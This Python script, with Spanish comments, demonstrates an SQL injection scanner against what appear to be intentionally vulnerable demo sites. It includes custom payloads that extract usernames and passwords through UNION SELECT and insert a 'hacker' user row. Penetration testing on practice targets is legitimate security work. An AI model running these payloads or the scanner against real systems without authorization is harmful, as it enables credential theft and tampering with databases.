#!/usr/bin/env python3
"""
Ejemplo de uso del SQL Injection Tester
=======================================

Este script muestra diferentes formas de usar la clase SQLInjectionTester
para casos específicos.
"""

from sql_injection_tester import SQLInjectionTester


def ejemplo_basico():
    """Ejemplo básico de uso"""
    print("=== EJEMPLO BÁSICO ===")
    tester = SQLInjectionTester()
    tester.run_test_suite()


def ejemplo_personalizado():
    """Ejemplo con configuración personalizada"""
    print("=== EJEMPLO PERSONALIZADO ===")
    
    # Configuración personalizada
    tester = SQLInjectionTester(
        timeout=15,     # 15 segundos de timeout
        delay=0.5       # 0.5 segundos entre solicitudes
    )
    
    # URLs específicas
    urls = [
        "http://testphp.vulnweb.com/artists.php?artist=1",
        "http://demo.testfire.net/bank/queryxpath.aspx?content=1"
    ]
    
    # Parámetros específicos
    parametros = ["id", "user", "search"]
    
    vulnerabilidades_encontradas = []
    
    for url in urls:
        for param in parametros:
            print(f"\nProbando {url} con parámetro '{param}'")
            vulns = tester.test_url(url, param)
            vulnerabilidades_encontradas.extend([(url, v[0], v[1], v[2]) for v in vulns])
    
    # Generar reporte
    tester.generate_report(vulnerabilidades_encontradas)


def ejemplo_single_url():
    """Ejemplo para probar una sola URL"""
    print("=== EJEMPLO UNA SOLA URL ===")
    
    tester = SQLInjectionTester(delay=0.2)
    
    # URL específica
    url = "http://testphp.vulnweb.com/listproducts.php?cat=1"
    
    print(f"Probando una sola URL: {url}")
    vulnerabilidades = tester.test_url(url, "cat")
    
    if vulnerabilidades:
        print("\n¡Vulnerabilidades encontradas!")
        for vuln_url, payload, errores in vulnerabilidades:
            print(f"- URL: {vuln_url}")
            print(f"  Payload: {payload}")
            print(f"  Errores: {', '.join(errores)}")
    else:
        print("\nNo se encontraron vulnerabilidades evidentes.")


def ejemplo_payloads_personalizados():
    """Ejemplo con payloads personalizados"""
    print("=== EJEMPLO PAYLOADS PERSONALIZADOS ===")
    
    tester = SQLInjectionTester()
    
    # Agregar payloads personalizados
    payloads_extra = [
        "' AND 1=2 UNION SELECT username, password FROM users--",
        "'; INSERT INTO users VALUES ('hacker', 'password')--",
        "' OR EXISTS(SELECT * FROM users WHERE username='admin')--"
    ]
    
    # Extender la lista de payloads
    tester.sqli_payloads.extend(payloads_extra)
    
    print(f"Usando {len(tester.sqli_payloads)} payloads (incluyendo personalizados)")
    
    # Probar con la lista extendida
    url = "http://testphp.vulnweb.com/artists.php?artist=1"
    vulnerabilidades = tester.test_url(url, "artist")
    
    print(f"Encontradas {len(vulnerabilidades)} vulnerabilidades potenciales")


if __name__ == "__main__":
    print("SQL INJECTION TESTER - EJEMPLOS DE USO")
    print("="*50)
    
    try:
        # Ejecutar ejemplos
        ejemplo_basico()
        print("\n" + "-"*50 + "\n")
        
        ejemplo_single_url()
        print("\n" + "-"*50 + "\n")
        
        ejemplo_personalizado()
        print("\n" + "-"*50 + "\n")
        
        ejemplo_payloads_personalizados()
        
    except KeyboardInterrupt:
        print("\n\nEjemplos interrumpidos por el usuario.")
    except Exception as e:
        print(f"\nError en los ejemplos: {e}")
